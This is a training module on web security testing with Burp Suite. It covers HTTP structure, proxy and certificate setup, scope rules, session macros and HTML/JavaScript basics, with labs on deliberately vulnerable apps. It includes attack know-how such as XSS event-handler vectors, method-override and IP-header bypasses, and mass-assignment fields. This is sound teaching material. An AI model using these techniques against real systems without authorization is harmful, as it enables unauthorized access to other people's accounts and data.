# Module 1: Web Foundations & Setting Up Burp Suite

Before modifying a single packet, you must be able to read raw web traffic the way browsers and servers do. Burp Suite is a **programmable intercepting proxy** — it sits between your browser and the target server, allowing you to inspect, pause, mutate, replay, and compare every byte flowing across HTTP/1.1, HTTP/2, and WebSockets.

---

## 1.1 HTTP Anatomy: What Actually Crosses the Wire

Every vulnerability in this book abuses an assumption about how an HTTP request is parsed, routed, authenticated, or rendered.

### Classic HTTP/1.1 Request & Response

```http
POST /api/v2/invoices/export?format=pdf HTTP/1.1
Host: app.example.test
Cookie: session=eyJhbGciOi...; theme=light
Authorization: Bearer eyJhbGciOiJSUzI1NiIs...
Content-Type: application/json
Origin: https://app.example.test
X-CSRF-Token: 9f8a7b6c5d4e
Content-Length: 42
Connection: close

{"invoiceId": 10482, "includeTax": true}
```

A matching response:

```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Set-Cookie: session=newtoken; Path=/; HttpOnly; Secure; SameSite=Lax
Strict-Transport-Security: max-age=31536000; includeSubDomains
Content-Security-Policy: default-src 'self'; script-src 'self'
X-Content-Type-Options: nosniff
Content-Length: 58

{"status":"queued","jobId":"a91c-44b2","downloadUrl":null}
```

**Critical mental model:** Headers and body are separated by an **empty line** (`\r\n\r\n`). In HTTP/1.1, the server knows where a request body ends using *either* `Content-Length` (exact byte count) *or* `Transfer-Encoding: chunked` (length-prefixed hex chunks ending in `0\r\n\r\n`). Disagreement between two servers on those two headers is the root cause of HTTP Request Smuggling (Module 8).

### HTTP/2 Pseudo-Headers and Multiplexing

Modern targets frequently speak **HTTP/2** over TLS. In Burp Suite's **Inspector** panel (on the right side of Repeater and Proxy), HTTP/2 requests display pseudo-headers starting with a colon:

```http
:method: POST
:path: /api/v2/orders
:scheme: https
:authority: app.example.test
content-type: application/json
cookie: session=abc123
```

Key security differences from HTTP/1.1:
- **Binary framing:** HTTP/2 does not natively separate headers with `\r\n` — yet when a front-end CDN *downgrades* HTTP/2 to an HTTP/1.1 back-end, header names or values containing CRLF (`\r\n`) or spaces can be injected during translation (**H2.CL / H2.TE smuggling**).
- **Multiplexing:** Multiple independent requests travel simultaneously over a **single TCP connection**. Burp exploits this to fire **Single-Packet Attacks** against race conditions with sub-millisecond synchronization.
- **Header casing:** HTTP/2 requires lowercase header names on the wire. Burp automatically displays them cleanly and lets you inspect exact framing via the Repeater **Inspector → Request attributes → Protocol** toggle.

### Security Controls Every Tester Must Recognize

| Mechanism | Purpose | Common Failure Mode |
| :--- | :--- | :--- |
| `HttpOnly` cookie flag | Blocks JavaScript `document.cookie` | Session theft via XSS |
| `Secure` cookie flag | Sends cookie only over HTTPS | Interception over plaintext HTTP downgrade |
| `SameSite=Lax/Strict/None` | Controls cross-site cookie attachment | CSRF (`None` without token, or `Lax` top-level GET/state change) |
| **Same-Origin Policy (SOP)** | Isolates DOM & responses across `(scheme, host, port)` | Broken by permissive CORS or `postMessage` wildcard origins |
| **CORS** (`Access-Control-Allow-Origin`) | Controlled opt-in exception to SOP | Reflecting untrusted `Origin` with `Allow-Credentials: true` |
| **CSP** (`Content-Security-Policy`) | Restricts script/frame/connect origins | Weak directives (`unsafe-inline`, JSONP CDNs, missing `base-uri`) |
| **HSTS** (`Strict-Transport-Security`) | Forces HTTPS in browser | Missing on subdomains, SSL stripping risk |

---

## 1.2 Burp Suite Editions: Community vs Professional (Non-AI)

| Feature | Community Edition | Professional Edition |
| :--- | :---: | :---: |
| Proxy, Intercept, HTTP/WS History, Match & Replace | Yes | Yes |
| Target Site Map & Engagement Scope | Yes | Yes |
| Repeater (HTTP/1.1, HTTP/2, Single-Packet Attack, Custom Actions) | Yes | Yes |
| Intruder | Yes *(throttled)* | Yes *(full speed)* |
| Decoder, Comparer, Sequencer, Logger, Organizer | Yes | Yes |
| Bambdas & Bambda Library | Yes | Yes |
| BApp Store Extensions & Montoya API | Yes | Yes |
| Project File Save / Resume on Disk | No *(temp project only)* | Yes |
| Burp Scanner (Passive & Active Crawl/Audit) | No | Yes |
| Burp Collaborator (OAST DNS/HTTP/SMTP) | No | Yes |
| Custom Scan Checks / Active BChecks | Limited | Yes *(full)* |

**Can you hunt real bugs with Community Edition?** Yes. A large share of high-value bug bounty findings (IDOR, logic flaws, auth/JWT bypasses, XSS, SSRF via external webhook) require **Repeater, Proxy, Decoder, and Bambdas**, all of which are completely free. You can pair Community with an external listener (such as `interactsh`) when you need OAST callbacks.

---

## 1.3 Installation, Performance Tuning & Browser Setup

### JVM Memory & Performance Tuning

Large single-page applications and multi-hour engagements generate thousands of HTTP records. Leaving Burp at default memory causes sluggish UI freezes.

1. Launch Burp Suite Desktop (latest stable installer from PortSwigger).
2. In your installation directory or startup launcher, allocate **50%–60% of available RAM** (e.g., `-Xmx4g` on an 8 GB machine, or `-Xmx8g` on a 16 GB machine) inside Burp's user options or `BurpSuitePro.vmoptions` / `BurpSuiteCommunity.vmoptions`.
3. Under **Settings → Network → Connections**, confirm reasonable timeouts (e.g., 30s response timeout) and configure upstream SOCKS/HTTP proxies only if routing through a VPN or jump host.

### Option A: Burp's Built-in Chromium Browser (Fastest & Safest)

Open **Proxy → Intercept → Open browser**.
- Pre-configured to proxy through `127.0.0.1:8080`.
- Trusts PortSwigger's CA certificate automatically.
- Includes **DOM Invader** pre-installed for client-side XSS and prototype pollution research.
- Isolated profile — zero risk of leaking personal cookies or extensions into client logs.

### Option B: External Firefox/Chrome with FoxyProxy

Sometimes you want your own DevTools, React/Vue inspectors, or multi-account container tabs (Firefox Multi-Account Containers are gold for access control testing!):

1. Verify Burp's listener is active at **Settings → Tools → Proxy → Proxy listeners**: `127.0.0.1:8080`.
2. In Firefox, install **FoxyProxy Standard** and add an HTTP proxy profile pointing to `127.0.0.1` port `8080`.
3. Toggle the proxy **ON**, visit `http://burpsuite` (or `http://127.0.0.1:8080`), and click **CA Certificate** to download `cacert.der`.
4. Open Firefox **Settings → Privacy & Security → Certificates → View Certificates → Authorities → Import**, select `cacert.der`, and check **Trust this CA to identify websites**.
5. **Tip for Firefox Multi-Account Containers:** Create three colored containers (`Admin`, `User-A`, `User-B`). All three share your Burp proxy while remaining 100% cookie-isolated.

### Mobile Device Quick Setup (Android / iOS)

1. In Burp Proxy Listeners, add a listener bound to your machine's LAN interface (e.g., `192.168.1.50:8080` — never expose to the public internet).
2. Configure the mobile device's Wi-Fi manual proxy to `192.168.1.50:8080`.
3. Browse to `http://burpsuite`, download the CA cert, and install/trust it:
   - **iOS:** Install profile *and* enable **Settings → General → About → Certificate Trust Settings**.
   - **Android 7+:** User certificates are ignored by default unless the app opts in via `network_security_config.xml`. On a rooted emulator/device, convert `cacert.der` to PEM (`openssl x509 -inform DER -in cacert.der -out cacert.pem`), hash subject (`openssl x509 -inform PEM -subject_hash_old -in cacert.pem | head -1`), rename to `<hash>.0`, and install into `/system/etc/security/cacerts/` (or inject a Magisk/tmpfs cert mount).

---

## 1.4 Disciplined Scoping & Noise Reduction

Before opening a target, **always set Target Scope**. Unscoped traffic pollutes your Site Map, slows down Logger, and risks accidentally sending active probes to third-party SaaS vendors (Stripe, Auth0, Intercom, Google Analytics).

1. Go to **Target → Scope settings**.
2. Choose **Use advanced scope control** (far more precise than basic prefix matching).
3. Add **Include in scope** rules using strict anchored regular expressions:
   - Protocol: `Any` (or `HTTPS` if HTTP redirects immediately)
   - Host/IP: `^app\.target-example\.com$` (Notice the escaped `\.` and `^...$` anchors! Leaving out `$` would accidentally match `app.target-example.com.attacker.net`.)
   - For wildcard programs (`*.example.com`): `^([a-zA-Z0-9-]+\.)*example\.com$`
4. Add **Exclude from scope** rules for dangerous/destructive paths:
   - `/logout` or `/signout` (prevents killing your own session during crawling)
   - `/billing/delete-account`, `/admin/wipe`, third-party payment callbacks
5. Right below the Site Map and HTTP History filter bars, click the filter bar and enable **Show only in-scope items**.
6. Under **Settings → Tools → Proxy → Miscellaneous**, consider enabling **Drop out-of-scope requests** during high-risk pentests (only when the app does not depend on third-party JS/CDN resources to load) or simply configure **TLS Pass Through** for noisy browser update domains (`.*mozilla\.org`, `.*google\.com`, `.*gstatic\.com`, `.*telemetry.*`).

---

## Practical Labs

### Lab 1.1: Intercept, Read, and Tamper With a Login Flow
- **Environment:** OWASP Juice Shop (`http://localhost:3000`) or PortSwigger Academy Login Lab.
- **Your Mission:** Capture a login request, inspect every header and body byte, alter parameters safely, and observe server behavior.
- **Steps:**
  1. Launch Burp's built-in browser from **Proxy → Intercept → Open browser**.
  2. Navigate to the login page and toggle **Intercept is on**.
  3. Submit credentials `test@example.com` / `wrongpass`.
  4. In Burp Proxy Intercept, observe the exact `POST` path, `Content-Type`, JSON/form body, and `Origin`/`Referer` headers.
  5. Press **Ctrl+R** (`Cmd+R` on macOS) to send the request to **Repeater**, then toggle **Intercept is off** and click **Forward** so the browser doesn't hang.
  6. Switch to **Repeater**, click **Send**, and examine the response status code (`401`/`403`/`200`), body error text, and `Set-Cookie` headers.
  7. Mutate the email value to test how the server handles unexpected types (e.g., `"email": 123`, `"email": null`, empty password `""`). Record differences in HTTP status, length, and response time.
- **Expected Evidence:** You can distinguish client-side HTML validation from real server-side validation and explain every cookie attribute returned.

### Lab 1.2: Strict Scope & TLS Pass-Through Configuration
- **Your Mission:** Eliminate background browser noise so 100% of your HTTP History reflects target logic.
- **Steps:**
  1. Open **Target → Scope settings**, check **Use advanced scope control**, and add `^localhost$` (or your lab host regex).
  2. Exclude `.*\.(png|jpg|jpeg|gif|woff2|css|svg|ico)$` in your HTTP History display filter (never exclude `.js`! JavaScript files contain hidden endpoints and secrets).
  3. Browse the app for 2 minutes. Verify **Proxy → HTTP history** shows only clean API/HTML/JS traffic.
  4. Open **Settings → Tools → Proxy → Miscellaneous → TLS pass through** and add a domain you never want Burp decrypting (e.g., `update\.googleapis\.com`).

---

## Quick Troubleshooting Checklist

| Symptom | Root Cause | Fix |
| :--- | :--- | :--- |
| Browser hangs loading every page | **Intercept is on** in Proxy tab | Toggle Intercept **off** or press Forward |
| `SEC_ERROR_UNKNOWN_ISSUER` on HTTPS | Burp CA cert not trusted in that browser | Re-import `cacert.der` or use Burp's built-in browser |
| `ERR_CONNECTION_REFUSED` | Proxy listener off or wrong port | Check **Settings → Proxy → Proxy listeners** (`127.0.0.1:8080`) |
| Missing requests in HTTP History | Display filter hiding `200`/`304`/in-scope/MIME | Click the HTTP History filter bar and verify toggles |
| Mobile app loads HTTP but fails HTTPS APIs | Android 7+ trust store or SSL pinning | Install CA in system store; verify pinning before assuming network issue |

---

## 1.5 Deep Dive: TCP, TLS Handshake, ALPN & HTTP Framing Internals

Understanding **what happens underneath HTTP** turns confusing proxy errors and edge-case bugs into obvious mechanics.

### The Full Connection Lifecycle When Burp Intercepts HTTPS
```text
Browser ──► TCP 3-way handshake ──► 127.0.0.1:8080 (Burp Proxy)
        ──► HTTP CONNECT target.example:443 HTTP/1.1
Burp    ◄── HTTP/1.1 200 Connection Established
Browser ──► TLS ClientHello (SNI: target.example, ALPN: [h2, http/1.1])
Burp    ──► Generates leaf cert signed by PortSwigger CA for target.example
        ◄── Browser verifies cert against trusted CA store (TLS session #1 established)

Burp    ──► Opens separate upstream TCP + TLS session #2 to real target.example:443
        ──► Negotiates ALPN (h2 or http/1.1) independently with origin/CDN!
        ──► Decrypts request from session #1, logs/mutates, re-encrypts onto session #2
```

**Why this two-leg model matters during testing:**
- **ALPN mismatch visibility:** Your browser might talk HTTP/2 to Burp while Burp downgrades (or upgrades) to HTTP/1.1 toward the server. Always confirm the *actual* upstream protocol inside **Repeater → Inspector → Request attributes → Protocol**!
- **Client-certificate / mTLS apps:** Some corporate portals require mutual TLS (mTLS). Configure your `.p12`/`.pfx` client certificate under **Settings → Network → TLS → Client TLS certificates** so Burp authenticates session #2 transparently.
- **Self-signed / legacy staging servers:** Burp negotiates older ciphers/TLS versions by default via Java TLS compatibility settings; if a legacy staging target fails TLS handshake, inspect **Dashboard → Event log** for the exact `SSLHandshakeException` alert before tweaking **Settings → Network → TLS → TLS negotiation**.

### HTTP/1.1 Transfer-Encoding: Chunked Wire Anatomy
When a server or client streams a body without knowing its final size upfront, it sends length-prefixed hexadecimal chunks:

```http
POST /api/stream HTTP/1.1
Host: app.example.test
Transfer-Encoding: chunked

5\r\n
hello\r\n
6\r\n
 world\r\n
0\r\n
\r\n
```

Look closely at the mechanics:
- `5` is hex for 5 bytes (`hello`), followed by CRLF (`\r\n`).
- `6` is hex for 6 bytes (` world`, including the leading space).
- `0\r\n\r\n` terminates the chunked message.
- **Chunk extensions:** RFC 9112 also allows `;ext=val` after a chunk size (`5;name=val\r\nhello\r\n`), and **trailers** after the terminating `0\r\n`! Security proxies frequently differ on how they strip or ignore chunk extensions and trailer headers — a common source of parser differentials (Module 14).

### HTTP/2 Binary Framing & HPACK Header Compression
Unlike plaintext HTTP/1.1, HTTP/2 transmits **binary frames** multiplexed over one TCP connection:
- Each logical request/response pair receives a **Stream ID** (`1, 3, 5, ...` for client-initiated streams).
- `HEADERS` frames carry compressed headers via **HPACK** (static/dynamic lookup tables + Huffman coding) — including lowercase pseudo-headers `:method`, `:scheme`, `:authority`, `:path`.
- `DATA` frames carry body bytes split cleanly according to stream flow-control windows.
- `SETTINGS`, `PING`, and `WINDOW_UPDATE` frames tune concurrency and connection keep-alive.
- **No `Connection`, `Keep-Alive`, `Transfer-Encoding`, or `Upgrade` hop-by-hop headers** are supposed to appear in HTTP/2 — seeing an intermediary accept them is an immediate red flag!

---

## 1.6 Burp Project Architecture, Upstream Proxies & Engagement Hygiene

### Designing Clean Project Files `[Pro Only]`
1. Create a **dedicated `.burp` project file per target or engagement** (e.g., `acme-q4-2026.burp`) inside an encrypted workspace directory. Never reuse one giant project across two different clients — accidental cross-client cookie reuse or data leaks are severe professional breaches.
2. Separate **User options** (saved globally across engagements: UI font size, hotkeys, Bambda Library, display theme) from **Project options** (per target: Scope, upstream proxy, platform auth, client TLS certs, Collaborator config, Collaborator polling).
3. Enable **Automatic Project Backup** only on encrypted local storage with adequate disk space (busy SPA projects easily reach 500 MB–2 GB).

### Chaining Burp Through Upstream Proxies & VPNs
Common professional scenarios under **Settings → Network → Connections → Upstream proxy servers**:
- **Testing via corporate VPN / SOCKS jump host:** Configure `SOCKS proxy` (`127.0.0.1:1080`) with **Do DNS lookups over SOCKS proxy** enabled so internal hostnames resolve inside the target network!
- **Routing Burp through a second proxy (e.g., mitmproxy / ZAP / Fiddler):** Set Destination host `*`, Proxy host `127.0.0.1`, Proxy port `8888`.
- **Per-host routing:** Send `*.internal.corp` via SOCKS jump host while sending `*.public.target` directly.

### Session Handling Rules (Keeping Auth Alive Automatically)
Nothing wastes more time than an expired CSRF token or rotating JWT breaking every Repeater/Intruder request:
1. Open **Settings → Sessions → Session handling rules**.
2. Add a rule scoped specifically to **In-scope URLs** (and check only tools that need it, e.g., Intruder / Repeater / Scanner).
3. Attach a **Cookie jar** or **Run a macro**:
   - **Macro example:** Request `GET /dashboard` → extract `csrf_token` via regex/custom parameter → automatically inject updated `csrf_token` into outgoing `POST` requests!
   - **JWT Refresh macro:** Detect `401 Unauthorized` → call `POST /api/auth/refresh` → update `Authorization: Bearer <new_token>` → replay the failed request seamlessly!

### Lab 1.3: Inspecting Live ALPN Negotiation & Building a CSRF Macro
- **Environment:** OWASP Juice Shop or PortSwigger CSRF lab.
- **Your Mission:** Observe TLS/HTTP protocol attributes in Inspector and automate a rotating token without touching source code.
- **Steps:**
  1. Open **Dashboard → Event log** while browsing your lab target to observe connection and TLS events.
  2. Open **Repeater**, inspect **Inspector → Request attributes → Protocol**, and toggle between HTTP/1.1 and HTTP/2 if supported by the lab host. Record any header casing or status differences.
  3. Under **Settings → Sessions → Macros**, record a 1-step `GET` request to a page returning a dynamic token, define a custom parameter extraction rule, and attach it to a **Session handling rule** scoped strictly to Repeater.
  4. Send a `POST` request with a deliberately stale token in Repeater; verify in **Logger** that Burp fetched a fresh token first and substituted it automatically!

---

## 1.7 Teacher's Walkthrough: Your Very First Hour With Burp Suite

Imagine a brand-new student sitting right beside me. Let's walk through what those first sixty minutes actually *feel* like — step by step, zero rushing.

### Think of HTTP Like a Postcard Inside a Sealed Envelope
- **TCP** is the postal road connecting your laptop to the server.
- **TLS (HTTPS)** is the tamper-proof sealed envelope hiding what you wrote from anyone peeking at the coffee-shop Wi-Fi.
- **HTTP** is the plain-text postcard inside the envelope: a destination line (`POST /login HTTP/1.1`), some sticky notes called **headers** (`Host:`, `Cookie:`, `Content-Type:`), one blank line telling the server *"okay, sticky notes are done!"*, and finally the **body** containing your actual message (`{"email":"you@example.com"}`).

When you configure Burp Suite as your proxy and trust Burp's CA certificate, you are simply asking your browser: *"Please hand the postcard to Burp first so I can read it, photocopy it, maybe tweak one word, and then Burp will seal it in a fresh envelope and deliver it to the real server."*

### The Single Biggest Day-One Mistake
Almost everyone leaves **Intercept is on**, opens a normal browser tab, and panics two seconds later when *every single website spins forever*. Nothing is broken! Burp is politely holding the postcard waiting for you to click **Forward** (`Ctrl+F` / `Cmd+F`).

**Here is the golden workflow I teach every student:**
1. Turn **Intercept off** (`Ctrl+T` / `Cmd+T`).
2. Browse the application normally for 5–10 minutes like an everyday user.
3. Let **Proxy → HTTP history** quietly collect every postcard for you in the background.
4. Click an interesting request, read the **Request** on the left and the **Response** on the right, and press **`Ctrl+R`** (`Cmd+R`) to copy it into **Repeater**.
5. Do almost all of your learning, tweaking, and experimenting safely inside **Repeater** — where your browser never freezes!

### Reading Headers Without Glazing Over
If a request has 20 headers, don't try to read all 20 at once. Put on your "security glasses" and spot the **five headers that tell 80% of the story**:
- **`Host:`** — Which website/tenant is being addressed?
- **`Cookie:` / `Authorization:`** — Who does the server think you are?
- **`Content-Type:`** — Is the body form data, JSON, XML, or a file upload?
- **`Origin:` / `Referer:`** — Which webpage triggered this request? (Huge clue for CSRF and CORS!)
- **Anything starting with `X-`** — Custom headers developers invented themselves (`X-Tenant-Id`, `X-API-Key`, `X-CSRF-Token`, `X-Forwarded-For`). Custom headers are where human assumptions live!

### Quick Accuracy Check: Common Beginner Myths
- **Myth:** *"HTTPS means the website is secure."*
  **Truth:** HTTPS only protects data *in transit* between your browser and the server. If the website has an SQL injection or IDOR bug, HTTPS happily delivers the attack inside a beautifully encrypted envelope!
- **Myth:** *"Burp's Community Edition is just a toy."*
  **Truth:** Every core manual testing skill — Proxy, HTTP History, Repeater, HTTP/2 Single-Packet Attack, Decoder, Comparer, Sequencer, Organizer, Logger, and Bambdas — works in Community Edition.

---

## 1.8 HTTP Fundamentals Quick Reference: Methods, Headers, Status Codes, Parameters & Cookies

Before you hunt complex vulnerabilities, you need effortless fluency with the five building blocks inside every Burp request and response. Keep this quick-reference handbook section bookmarked whenever a response surprises you.

### HTTP Methods (Verbs)
An HTTP method tells the server *what action* you want to perform on a resource. Developers often assume browsers only send `GET` and `POST`, so alternative methods slip past access controls or CSRF checks.

| Method | Normal Purpose | What to Check as a Tester |
| :--- | :--- | :--- |
| **`GET`** | Fetch data (should be read-only) | Sensitive data/tokens leaked in URL, logs, or `Referer`; state changes over `GET` (CSRF!) |
| **`POST`** | Create data or submit a form/action | Missing CSRF protection, mass assignment in body, duplicate submission/race conditions |
| **`PUT`** | Replace an entire resource | Can you upload arbitrary files or overwrite another user's object (IDOR)? |
| **`PATCH`** | Partially update a resource | Adding unexpected fields (`"role":"admin"`, `"isVerified":true`) that the server accepts |
| **`DELETE`** | Delete a resource | Missing authorization check when changing the ID, or unauthenticated deletion |
| **`HEAD`** | Same as `GET`, headers only (no body) | Sometimes bypasses naive auth middleware written only for `if (req.method === 'GET')` |
| **`OPTIONS`** | Ask what methods/CORS rules are allowed | Reveals `Allow:` methods and misconfigured `Access-Control-Allow-*` headers |
| **`TRACE`** | Echoes the request back (debugging) | Rarely enabled today; can reveal headers added by upstream proxies |

> **Method Override Trick:** Even when a server blocks `PUT` or `DELETE`, frameworks sometimes honor `?_method=DELETE` or headers like `X-HTTP-Method-Override: PUT` inside a normal `POST`.

### Essential HTTP Headers (Request & Response)
Headers are `Name: Value` pairs carrying metadata around the request or response body.

| Header | Side | Why Bug Hunters Care |
| :--- | :--- | :--- |
| **`Host`** | Request | Identifies the target site; swapping it can test password-reset poisoning or virtual-host routing |
| **`Authorization`** | Request | Usually carries `Bearer <JWT>` or `Basic <base64>` credentials |
| **`Cookie`** | Request | Carries session IDs and app preferences back to the server |
| **`Content-Type`** | Both | Tells the parser how to read the body (`application/json`, `application/xml`, `application/x-www-form-urlencoded`, `multipart/form-data`) |
| **`Origin` / `Referer`** | Request | Shows which page sent the request (core to CSRF and CORS checks) |
| **`User-Agent`** | Request | Browser/app identifier — occasionally logged unsafely (Blind XSS) or queried in SQL |
| **`X-Forwarded-For` / `X-Real-IP`** | Request | Sometimes trusted blindly to bypass IP rate limits or admin allowlists |
| **`Set-Cookie`** | Response | Creates or updates browser cookies and their security flags |
| **`Location`** | Response | Redirect destination on `3xx` responses (check for Open Redirects and sensitive tokens in URLs) |
| **`Content-Security-Policy`** | Response | Browser rulebook restricting where scripts, frames, and images may load from |
| **`Access-Control-Allow-Origin`** | Response | Decides which external websites may read the response via JavaScript (CORS) |
| **`X-Frame-Options`** | Response | Prevents other sites from embedding this page inside an `<iframe>` (Clickjacking) |
| **`Strict-Transport-Security`** | Response | Forces HTTPS (HSTS) so browsers refuse plain HTTP downgrades |
| **`Cache-Control`** | Response | Controls whether sensitive responses get cached by browsers or shared CDNs |
| **`Server` / `X-Powered-By`** | Response | Reveals backend tech/versions (useful for fingerprinting, usually informational alone) |

### HTTP Status Codes (What They Actually Tell You)
Read status codes like a detective comparing *before* and *after* edits in Repeater — a change from `403` to `200` or from `404` to `500` tells you immediately that your input hit a different code path.

| Range | Code | Plain-English Meaning | Testing Clue |
| :--- | :--- | :--- | :--- |
| **`2xx`** | `200 OK` | Request succeeded | Check body size too — some apps return `200 OK` with `"error":"denied"` inside JSON! |
| **`2xx`** | `201 Created` / `204 No Content` | New item created / action succeeded with empty body | Confirm whether an unauthorized action actually changed state |
| **`3xx`** | `301` / `302` / `307` | Redirect to `Location:` header | Inspect the `302` response body in Burp! Sometimes apps send sensitive HTML *alongside* a redirect |
| **`3xx`** | `304 Not Modified` | Cached version is still valid | Remove `If-None-Match` / `If-Modified-Since` in Repeater to see the full response |
| **`4xx`** | `400 Bad Request` | Malformed syntax or failed validation | Your payload broke parsing (common SQL/JSON/XML clue) |
| **`4xx`** | `401 Unauthorized` | Server doesn't know *who* you are (missing/bad login) | Session expired, token invalid, or auth header missing |
| **`4xx`** | `403 Forbidden` | Server knows who you are, but says *no* | Prime spot to test path/method/header access-control bypasses |
| **`4xx`** | `404 Not Found` | Route or object doesn't exist — *or is hidden* | Comparing `404` vs `403` can reveal valid usernames, IDs, or private routes |
| **`4xx`** | `405 Method Not Allowed` | Path exists, wrong HTTP verb | Switch `GET` ↔ `POST` ↔ `PUT` ↔ `PATCH` ↔ `DELETE`! |
| **`4xx`** | `415 Unsupported Media Type` | Wrong `Content-Type` | Try JSON vs form-encoded vs XML |
| **`4xx`** | `429 Too Many Requests` | Rate limit triggered | Check whether limits apply per-IP, per-user, or can be bypassed in authorized labs |
| **`5xx`** | `500 Internal Server Error` | Unhandled backend crash | Huge clue for injection, deserialization, or missing error handling (watch for stack traces!) |
| **`5xx`** | `502` / `503` / `504` | Proxy/gateway failed or timed out | A `504` right after a `sleep(5)` payload can confirm blind time-based behavior |

### Input Parameters: Every Place User Input Hides
Beginners only test `?id=1` in the URL. Real vulnerabilities live in *every* part of an HTTP request that the server parses:
1. **Query string parameters:** `/search?q=coffee&page=2&sort=asc`
2. **Form body parameters (`application/x-www-form-urlencoded`):** `email=a@b.com&role=user`
3. **JSON / GraphQL bodies (`application/json`):** `{"user":{"id":42},"filter":"active"}` — watch nested objects, arrays, and booleans!
4. **XML / SOAP bodies (`application/xml`):** `<user><id>42</id></user>` — prime XXE surface
5. **Multipart file uploads (`multipart/form-data`):** Both the *file contents* **and** metadata (`filename="avatar.png"`, `Content-Type: image/png`)
6. **URL path segments:** `/api/v1/users/42/invoices/99` — REST apps hide IDs directly in the path
7. **URL fragments (`#section`):** Never sent to the server, *only* read by client-side JavaScript (huge DOM XSS source!)
8. **HTTP headers & Cookies:** `User-Agent`, `Referer`, `Accept-Language`, `X-Forwarded-For`, and `Cookie: theme=dark`

### Cookies at a Glance (How Sessions Ride Every Request)
Because HTTP is **stateless** (the server forgets you after every response), websites hand your browser a **cookie** via `Set-Cookie`. Your browser automatically attaches matching cookies on every subsequent request.

```http
Set-Cookie: session=k9X2pLm7Q4rTz8Vb; Path=/; Domain=.example.com; Max-Age=3600; Secure; HttpOnly; SameSite=Lax
```

| Attribute | What It Does | Security Impact If Missing or Weak |
| :--- | :--- | :--- |
| **`HttpOnly`** | Blocks JavaScript (`document.cookie`) from reading the cookie | XSS can steal the session cookie directly |
| **`Secure`** | Only sends the cookie over HTTPS | Network eavesdroppers on plain HTTP can capture it |
| **`SameSite`** | Controls cross-site sending (`Strict`, `Lax`, or `None`) | Missing or `None` opens the door to CSRF attacks |
| **`Domain`** | Which hosts receive the cookie (`example.com` vs `.example.com`) | Overly broad `.example.com` shares cookies with every subdomain (even a forgotten vulnerable one!) |
| **`Path`** | Restricts cookie to a URL prefix (e.g., `/admin`) | Not a strong security boundary by itself (browser same-origin JS can still bypass path scoping via iframes) |
| **`Expires` / `Max-Age`** | How long the cookie lives | Excessively long lifetimes widen the window if a token leaks |

*(For attacking weak/unsigned cookies, see **Module 4.11: Cookie Manipulation & Cookie Security Flaws**.)*

---

## 1.9 HTML Basics for Bug Hunting

You do not need to be a frontend designer — you only need to read HTML the way a **browser parser** reads it, so you can spot *where your input lands* and *what tags can act*.

### The Structure of an HTML Element
```html
<input type="text" name="username" value="USER_INPUT" class="field">
<!--   ^           ^                      ^                        -->
<!--   attribute   attr name              attr value               -->
<!-- (tag: <input>) · this line is an HTML comment                 -->
```
- **Tags** (`<p>`, `<a>`, `<input>`, `<script>`, `<img>`, `<svg>`, `<iframe>`) define *what* the element is.
- **Attributes** (`href`, `src`, `value`, `onclick`, `onerror`, `onload`) give the tag properties or **event handlers** that execute JavaScript.
- **Comments** (`<!-- ... -->`) are invisible on screen, *not* invisible in Burp! Developers accidentally leave admin paths, TODO notes, test accounts, or disabled debug forms inside HTML comments.
- **HTML Entities** (`&lt;` = `<`, `&gt;` = `>`, `&quot;` = `"`, `&#39;` = `'`, `&amp;` = `&`) tell the browser *"render this as harmless text, do NOT treat it as HTML markup."* If your `<` comes back as `&lt;` in the raw HTTP response, HTML injection is usually blocked in that exact spot.

### Security-Sensitive HTML Tags Every Tester Knows

| Tag / Feature | Why It Matters for Bug Hunting |
| :--- | :--- |
| **`<form action="..." method="POST">`** | Shows where data goes and reveals **hidden inputs** (`<input type="hidden" name="price" value="10">`, `csrf`, `role`, `redirectUrl`) |
| **`<script>`** | Runs JavaScript directly (or loads external `.js` bundles worth reading in Module 3!) |
| **`<img src=x onerror=...>` / `<svg onload=...>`** | Executes JavaScript via event handlers even when `<script>` tags are blocked |
| **`<a href="...">`** | Accepts `javascript:` URLs if the scheme is not allowlisted (XSS) or arbitrary hosts (phishing/open redirect) |
| **`<iframe>`** | Embeds another page — central to Clickjacking, SSRF in PDF generators, and `postMessage` bugs |
| **`<base href="...">`** | Changes the base URL for all relative links/scripts on the page (classic CSP nonce bypass!) |
| **`<meta http-equiv="refresh" content="0;url=...">`** | Can redirect victims even without JavaScript (HTML Injection!) |

### The Golden Rule: Raw HTTP Response ≠ DevTools "Elements" Tab
When you inspect a page in DevTools **Elements**, you are looking at the *already parsed and JS-modified* DOM tree. Always check **Burp Repeater's raw Response** first so you see the exact quotes, backslashes, and tags the server actually sent.

---

## 1.10 JavaScript Basics for Bug Hunting

Modern web apps push huge chunks of logic into JavaScript files. Reading just enough JS to follow *where data comes from* and *where it goes* unlocks hidden endpoints, DOM XSS, logic flaws, and client-side auth bypasses.

### 1. Spotting Variables, Functions & Conditionals
You don't need to memorize every framework. Look for the **decision points**:
```javascript
const user = JSON.parse(localStorage.getItem('user')); // Source: client-controlled!
if (user.role === 'admin') {
  fetch('/api/internal/export?userId=' + user.id);     // Hidden endpoint!
}
```
Notice two instant discoveries in four lines:
1. A hidden API route (`/api/internal/export`) you might never see as a normal user.
2. Client-side UI gating (`if (user.role === 'admin')`) — always replay that API call from a **normal user** session in Burp to check if the *backend* actually enforces it!

### 2. Sources & Sinks (The Mental Model for DOM Bugs)
- **Sources** = where attacker-controlled data *enters* JS:
  - `location.search`, `location.hash`, `location.href`, `document.referrer`, `window.name`, `localStorage`, `sessionStorage`, `event.data` (from `postMessage`), and API JSON responses.
- **Sinks** = dangerous functions that *execute or render* that data:
  - HTML/DOM sinks: `innerHTML`, `outerHTML`, `document.write()`, `insertAdjacentHTML()`, React `dangerouslySetInnerHTML`, jQuery `.html()`
  - JS execution sinks: `eval()`, `Function()`, `setTimeout("string")`, `setInterval("string")`
  - Navigation sinks: `location.href = userUrl`, `window.open(userUrl)` (watch for `javascript:` or open redirects!)
- **Safe alternative to recognize:** `element.textContent = userInput` treats input as plain text and is *not* vulnerable to HTML/JS injection.

### 3. Reading `fetch()`, `localStorage` & `postMessage`
- **`fetch('/api/...', { method: 'POST', headers: {...}, body: JSON.stringify(...) })`** reveals exact API paths, HTTP methods, custom headers, and expected JSON keys.
- **`localStorage` / `sessionStorage`** often store JWTs or feature flags. Unlike `HttpOnly` cookies, *any* XSS can read them immediately.
- **`window.addEventListener('message', (e) => { ... })`** accepts cross-window messages — always check if `e.origin` is compared with strict equality (`===`).
